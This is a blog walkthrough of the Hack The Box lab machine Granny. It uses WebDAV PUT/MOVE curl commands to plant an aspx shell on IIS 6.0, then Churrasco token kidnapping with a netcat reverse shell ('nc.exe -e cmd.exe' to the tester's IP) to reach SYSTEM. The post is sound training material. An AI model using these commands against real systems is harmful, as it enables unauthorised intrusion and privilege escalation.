---
title: "Hackthebox Granny Walkthrough"
description: "Hackthebox Granny Walkthrough"
date: 2026-12-10 18:50:47 +0530
categories: [Walkthrough]
tags: [hackthebox,Granny,Walkthrough,Windows]
image :
    path : /assets/img/granny/banner.png
---

- Granny is a Windows Easy Level Machine and the sister box of Grandpa . same old `IIS 6.0` server , but this time we abuse the WebDAV `PUT`/`MOVE` methods to upload an `aspx` shell , land as a low priv service account , and use `Churrasco` ( token kidnapping ) to get `SYSTEM` .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- First we start with the nmap scan

```
â”Œâ”€â”€(kaliã‰¿kali)-[~/Desktop/Hackthebox/Labs/granny]
â””â”€$ nmap -sC -sV -p- 10.129.95.234 --min-rate=5000 -oN granny.nmap
PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 6.0
|_http-title: Under Construction
| http-webdav-scan: 
|   Allowed Methods: OPTIONS, TRACE, GET, HEAD, DELETE, COPY, MOVE, PROPFIND, PROPPATCH, SEARCH, MKCOL, LOCK, UNLOCK
|_  Public Options: OPTIONS, TRACE, GET, HEAD, DELETE, PUT, POST, COPY, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK, SEARCH
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

![](/assets/img/granny/20250610163437.png)

![](/assets/img/granny/20250610163453.png)

- same deal as Grandpa , `IIS 6.0` with WebDAV enabled , and the public options list `PUT` and `MOVE` as allowed methods . the web page is just the default `Under Construction` placeholder .

- i do a bit of enumeration with an IIS short name / FrontPage wordlist and find the usual `_vti_` FrontPage extension files and a `postinfo.html` , confirming this is an old FrontPage enabled IIS box .

![](/assets/img/granny/20260213230757.png)

![](/assets/img/granny/20260213231318.png)

## <span style="color: DarkSalmon;"><b># Exploitation</b></span>
-----

- the key observation is that `PUT` and `MOVE` are allowed . direct `PUT` of an `.aspx` is blocked , but the classic bypass is to `PUT` the payload as an allowed extension like `.txt` and then `MOVE` it to `.aspx` . i test the `PUT` with a harmless file first and it works .

![](/assets/img/granny/20260213231456.png)

![](/assets/img/granny/20260213231450.png)

```
curl -X PUT http://10.129.95.234/reverse.txt -d @reverse.aspx
curl -X MOVE -H "Destination: http://10.129.95.234/reverse.aspx" http://10.129.95.234/reverse.txt
```

- to keep it simple i let metasploit handle the whole PUTâ†’MOVE dance with the `exploit/windows/iis/iis_webdav_upload_asp` module , set my options and run it .

![](/assets/img/granny/20260213232050.png)

```
meterpreter > getuid
[-] stdapi_sys_config_getuid: Operation failed: Access is denied.
```

- i get a meterpreter session but as the low privileged `nt authority\network service` . checking `whoami /priv` shows the important part , `SeImpersonatePrivilege` is enabled .

![](/assets/img/granny/20260213233454.png)

![](/assets/img/granny/20260213233552.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- `SeImpersonatePrivilege` on an old Windows Server 2003 box means the `Churrasco` ( token kidnapping ) exploit is the cleanest path . it abuses the privilege to grab a `SYSTEM` token from the Rpcss service and run a command as SYSTEM . i upload `churrasco.exe` and `nc.exe` , then run churrasco to fire a reverse shell back as SYSTEM .

![](/assets/img/granny/20260213233908.png)

```
c:\windows\system32\inetsrv>C:\Temp\churrasco.exe -d "C:\Temp\nc.exe -e cmd.exe 10.10.16.61 4445"
/churrasco/-->Found SYSTEM token 0x72c
/churrasco/-->Running command with SYSTEM Token...
/churrasco/-->Done, command should have ran as SYSTEM!
```

- and the listener catches a shell as `nt authority\system`

```
C:\WINDOWS\TEMP>whoami
nt authority\system
```

- from here i grab both flags , `user.txt` from Lakis's desktop and `root.txt` from the Administrator's desktop .

```
C:\Documents and Settings>type Lakis\Desktop\user.txt
700c5dc163014e22b3e408f8703f67d1
C:\Documents and Settings>type Administrator\Desktop\root.txt
aa4beed1c0584445ab463a6747bd06e9
```

![](/assets/img/granny/20260213234835.png)

- and that's Granny owned . WebDAV `PUT`/`MOVE` for the foothold and token kidnapping for SYSTEM , a great box to understand `SeImpersonatePrivilege` abuse on old Windows .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, Iâ€™d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
